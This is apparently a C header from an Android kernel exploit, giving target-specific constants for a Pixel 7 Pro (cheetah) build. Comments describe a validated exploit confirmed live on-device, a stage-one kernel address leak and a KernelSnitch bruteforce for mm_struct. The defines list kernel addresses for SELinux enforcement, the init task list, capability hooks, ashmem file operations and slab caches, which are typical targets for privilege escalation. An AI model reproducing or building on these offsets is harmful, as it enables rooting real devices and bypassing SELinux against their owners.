#ifndef OPTIMIZED_TARGET_H
#define OPTIMIZED_TARGET_H

/*
 * Pixel 7 Pro (cheetah), CP1A.260405.005.
 *
 * Kernel: 6.1.145-android14-11-gfa1d6308d1fe-ab14691759
 * Fingerprint: google/cheetah/cheetah:16/CP1A.260405.005/15001963:user/release-keys
 *
 * Constants are taken verbatim from the validated CP1A exploit and are
 * confirmed live on-device: stage 1 leaks with
 *   rb write pc=ffffff8002002938 left=ffffff80021274c8
 * which matches STAGE0_LOGGERS_0_1 / STAGE0_RANDOM_BOOT_ID_DATA below.
 *
 * Unlike CP41, this kernel really is loaded at PHYS_OFFSET + 0x10000, so the
 * linear-map delta is 0x10000 and STAGE0_LINEAR_BASE is 0xffffff8000010000.
 */

#define BUILD_VARIANT_LABEL "cheetah-CP1A.260405.005"

/* Exploit tuning: use the shared defaults (MM_STRUCT_SZ 1024,
 * KSNITCH_COLLISIONS 8).
 *
 * Tried and rejected: the modular build's MM_STRUCT_SZ 0x500. Measured on
 * device, stride 1280 makes the KernelSnitch bruteforce find no mm_struct at
 * all ("workspace probe failed", objs_per_slab=25), whereas 1024 reliably
 * finds one. The real mm_struct objects sit on 1024 boundaries here, so
 * sizeof(mm_struct) rounds to a 1024 stride on 6.1.145 just as it does on
 * 6.1.162. Do not "fix" this to 0x500 again.
 */

#define ASHMEM_MISC_FOPS 0xffffffc00a16c080ULL
#define ASHMEM_FOPS 0xffffffc00927fe88ULL
#define ASHMEM_IOCTL 0xffffffc008c322c8ULL
#define ASHMEM_COMPAT_IOCTL 0xffffffc008c32c00ULL
#define ASHMEM_MMAP 0xffffffc008c32c58ULL
#define ASHMEM_OPEN 0xffffffc008c32e78ULL
#define ASHMEM_RELEASE 0xffffffc008c32f00ULL
#define ASHMEM_SHOW_FDINFO 0xffffffc008c33020ULL
#define CONFIGFS_READ_ITER 0xffffffc0084637e0ULL
#define CONFIGFS_BIN_WRITE_ITER 0xffffffc008463d10ULL
#define COPY_SPLICE_READ 0xffffffc0083e57c0ULL

#define INIT_TASK_TASKS 0xffffffc00a00fb50ULL
#define SELINUX_ENFORCING 0xffffffc00a249400ULL
#define SECURITY_CAPABLE_HEAD 0xffffffc0095cbf38ULL
#define KMALLOC_CACHES 0xffffffc0095cba38ULL
#define ANON_PIPE_BUF_OPS 0xffffffc0091091d0ULL

#define KIMAGE_TEXT_BASE 0xffffffc008010000ULL
#define P0_PAGE_OFFSET 0xffffff8000000000ULL
#define P0_PHYS_OFFSET 0x80000000ULL
#define P0_KERNEL_PHYS_LOAD 0x80010000ULL

#define STAGE0_LINEAR_BASE 0xffffff8000010000ULL
#define STAGE0_NFULNL_LOGGER 0xffffff80020029c8ULL
#define STAGE0_LOGGERS_0_1 0xffffff8002002938ULL
#define STAGE0_RANDOM_BOOT_ID_DATA 0xffffff80021274c8ULL
#define STAGE0_INIT_TASK 0xffffff800200f600ULL
#define STAGE0_SYSCTL_BOOTID 0xffffff800226a498ULL
#define STAGE0_ROOT_TASK_GROUP 0xffffff80021f7580ULL

#endif
